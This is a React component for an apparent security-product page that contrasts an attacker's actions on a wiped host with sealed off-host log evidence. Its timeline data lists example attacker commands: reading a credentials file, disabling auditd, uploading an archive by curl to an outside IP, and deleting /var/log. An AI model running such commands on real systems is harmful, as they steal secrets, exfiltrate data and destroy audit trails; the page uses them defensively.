import { useState } from 'react'
import { Check, CheckCircle2, Copy, XCircle } from 'lucide-react'

const TIMELINE_ROWS = [
  {
    ts: '14:01:12Z',
    hostCmd: 'cat /opt/hsp-decoy/.aws_prod_credentials',
    hostState: 'Log deleted locally at 14:01:26Z',
    vaultTech: 'T1552.001 · Canary Tripwire',
    vaultProof: 'Merkle leaf #04 (0x00 || sha256) sealed at receipt 14:01:12.041Z'
  },
  {
    ts: '14:01:18Z',
    hostCmd: 'auditctl -D && auditctl -e 0',
    hostState: 'Rejected by kernel (-EPERM: auditd -e 2 lock)',
    vaultTech: 'T1562.001 · Impair Defenses',
    vaultProof: 'EXECVE argv=["auditctl","-D"] signed by TPM2 ECDSA P-256'
  },
  {
    ts: '14:01:22Z',
    hostCmd: 'curl -k -T stage.tar https://198.51.100.77/drop',
    hostState: 'Bash history cleared (HISTFILE=/dev/null)',
    vaultTech: 'T1041 · Zeek OOB Flow Ledger',
    vaultProof: '1,048,576 B egress from hsp-gw · 0 B & 0 sessions to hsp-db:5432'
  },
  {
    ts: '14:01:26Z',
    hostCmd: 'systemctl kill -s SIGKILL rsyslogd && rm -rf /var/log/*',
    hostState: '/var/log empty (0 files remaining on host)',
    vaultTech: 'T1070.002 + Silence Pinpoint',
    vaultProof: 'Hex PROCTITLE decoded + signed heartbeat gap flagged at 14:01:27Z'
  }
] as const

const DRILL_CMD = `# Run Purple-Team Breach Drill & Verify RFC 6962 Merkle Inclusion Proofs
python3 scripts/hsp-breach-drill.py --output-dir /tmp/hsp-drill --incident-id DRILL-2026-001

# Export Live Vault Evidence Pack (2-of-N Hardware Key Quorum via ssh-keygen -Y)
sudo hsp-incident freeze --incident-id INC-2026-001 \\
  --custodian-a alice --custodian-b bob --sig-a alice.sig --sig-b bob.sig`

export function FlightRecorderPanel() {
  const [copied, setCopied] = useState(false)

  const copyCmd = () => {
    navigator.clipboard?.writeText(DRILL_CMD)
    setCopied(true)
    setTimeout(() => setCopied(false), 1800)
  }

  return (
    <div>
      {/* Editorial Section Header (/0.2) */}
      <div className="border-b border-[#232830] pb-6">
        <div className="font-mono-tech text-xs text-[#858e9c]">
          /0.2 POST-BREACH FLIGHT RECORDER (<span translate="no">HSP-VAULT · 10.20.0.18:6514</span>)
        </div>
        <h2 className="font-display mt-2 text-balance text-2xl font-semibold tracking-[-0.024em] text-[#f3f4f6] sm:text-[30px]">
          Root compromise wipes the host.{' '}
          <span className="text-[#858e9c]">The off-host Merkle ledger keeps the timeline intact.</span>
        </h2>
        <p className="mt-3 max-w-[68ch] text-sm leading-relaxed text-[#c2c8d1]">
          &ldquo;We never promise you won&rsquo;t be breached; we guarantee you won&rsquo;t be blind.&rdquo;{' '}
          <code className="font-mono-tech text-xs text-[#f3f4f6]" translate="no">hsp-vault</code> accepts one-way{' '}
          <code className="font-mono-tech text-xs text-[#f3f4f6]" translate="no">x509/name</code> mutual-TLS ingestion with{' '}
          <code className="font-mono-tech text-xs text-[#f3f4f6]" translate="no">sshd</code> masked, sealing 60&nbsp;s hash-chained
          batches and passive Zeek egress byte counts for cyber-insurance loss quantification.
        </p>
      </div>

      {/* 3 Structural Invariant Strip (1px divided architectural row, zero rounded bubble cards) */}
      <div className="mt-8 grid grid-cols-1 divide-y divide-[#232830] border border-[#232830] bg-[#101317] rounded-[10px] md:grid-cols-3 md:divide-x md:divide-y-0">
        <div className="p-5">
          <div className="font-mono-tech text-[11px] text-[#858e9c]">01 // RFC 6962 MERKLE TREE</div>
          <h3 className="mt-1.5 text-sm font-semibold text-[#f3f4f6]">Domain-separated inclusion proofs</h3>
          <p className="mt-1.5 text-xs leading-relaxed text-[#c2c8d1]">
            60&nbsp;s log slices hash-chained and signed via OpenSSL&nbsp;3 <code className="font-mono-tech" translate="no">tpm2</code>{' '}
            ECDSA P-256 keys with RFC&nbsp;3161 timestamp anchors.
          </p>
        </div>
        <div className="p-5">
          <div className="font-mono-tech text-[11px] text-[#858e9c]">02 // OUT-OF-BAND ZEEK SENSOR</div>
          <h3 className="mt-1.5 text-sm font-semibold text-[#f3f4f6]">Conditional negative DB proof</h3>
          <p className="mt-1.5 text-xs leading-relaxed text-[#c2c8d1]">
            Passive IP-less SPAN interface (<code className="font-mono-tech" translate="no">hsp-tap</code>) measures exact outbound bytes and
            verifies <code className="font-mono-tech" translate="no">0&nbsp;B</code> reached <code className="font-mono-tech" translate="no">hsp-db:5432</code>.
          </p>
        </div>
        <div className="p-5">
          <div className="font-mono-tech text-[11px] text-[#858e9c]">03 // 2-OF-N HARDWARE QUORUM</div>
          <h3 className="mt-1.5 text-sm font-semibold text-[#f3f4f6]">Dual custodian freeze gate</h3>
          <p className="mt-1.5 text-xs leading-relaxed text-[#c2c8d1]">
            Exporting an Incident Evidence Pack requires two distinct <code className="font-mono-tech" translate="no">ssh-keygen -Y verify</code>{' '}
            signatures against <code className="font-mono-tech" translate="no">allowed_custodians</code>.
          </p>
        </div>
      </div>

      {/* Side-by-Side Forensic Reconstruction Diff Table */}
      <div className="hsp-panel mt-6 overflow-hidden">
        <div className="grid grid-cols-1 border-b border-[#232830] bg-[#0c0e11] text-xs font-medium lg:grid-cols-12">
          <div className="border-b border-[#232830] px-5 py-3 text-[#f85149] lg:col-span-5 lg:border-r lg:border-b-0">
            Compromised Guest View (<span className="font-mono-tech" translate="no">hsp-gw /var/log</span> after root wipe)
          </div>
          <div className="px-5 py-3 text-[#2ea043] lg:col-span-7">
            Off-Host Sealed Evidence (<span className="font-mono-tech" translate="no">hsp-vault /var/lib/hsp-vault/chain</span>)
          </div>
        </div>

        <div className="divide-y divide-[#232830]">
          {TIMELINE_ROWS.map((row) => (
            <div key={row.ts} className="grid grid-cols-1 text-xs lg:grid-cols-12">
              {/* Left: Compromised Host */}
              <div className="flex flex-col justify-between gap-1.5 border-b border-[#232830]/60 bg-[#08090a] px-5 py-3.5 lg:col-span-5 lg:border-r lg:border-b-0">
                <div className="flex items-center gap-2">
                  <span className="font-mono-tech text-[11px] text-[#586170] tabular-nums" translate="no">
                    {row.ts}
                  </span>
                  <code className="font-mono-tech truncate text-[#f3f4f6]" translate="no">
                    {row.hostCmd}
                  </code>
                </div>
                <div className="flex items-center gap-1.5 text-[#858e9c]">
                  <XCircle className="h-3.5 w-3.5 shrink-0 text-[#f85149]" aria-hidden="true" />
                  <span>{row.hostState}</span>
                </div>
              </div>

              {/* Right: Sealed Vault Proof */}
              <div className="flex flex-col justify-between gap-1.5 bg-[#101317] px-5 py-3.5 lg:col-span-7">
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <span className="font-mono-tech rounded-[4px] border border-[#2ea043]/30 bg-[#2ea043]/10 px-2 py-0.5 text-[11px] font-medium text-[#2ea043]" translate="no">
                    {row.vaultTech}
                  </span>
                  <span className="font-mono-tech text-[11px] text-[#858e9c] tabular-nums" translate="no">
                    Receipt {row.ts}
                  </span>
                </div>
                <div className="flex items-center gap-1.5 text-[#c2c8d1]">
                  <CheckCircle2 className="h-3.5 w-3.5 shrink-0 text-[#2ea043]" aria-hidden="true" />
                  <span>{row.vaultProof}</span>
                </div>
              </div>
            </div>
          ))}
        </div>
      </div>

      {/* Reproducible Breach Drill Terminal */}
      <div className="hsp-terminal mt-6 overflow-hidden">
        <div className="flex items-center justify-between border-b border-[#232830] bg-[#0c0e11] px-4 py-2.5">
          <span className="font-mono-tech text-xs text-[#858e9c]">
            Purple-Team Breach Drill &amp; Quorum Freeze CLI
          </span>
          <button
            type="button"
            onClick={copyCmd}
            aria-label="Copy breach drill and quorum freeze commands"
            className="inline-flex min-h-[32px] items-center gap-1.5 rounded-[4px] border border-[#323944] bg-[#161a20] px-2.5 py-1 font-sans text-xs font-medium text-[#f3f4f6] transition-colors hover:bg-[#1d222a]"
          >
            {copied ? (
              <>
                <Check className="h-3.5 w-3.5 text-[#2ea043]" aria-hidden="true" />
                <span>Copied</span>
              </>
            ) : (
              <>
                <Copy className="h-3.5 w-3.5" aria-hidden="true" />
                <span>Copy commands</span>
              </>
            )}
          </button>
        </div>
        <pre className="overflow-x-auto p-4 text-xs leading-relaxed text-[#c2c8d1]" translate="no">
          {DRILL_CMD}
        </pre>
      </div>
    </div>
  )
}
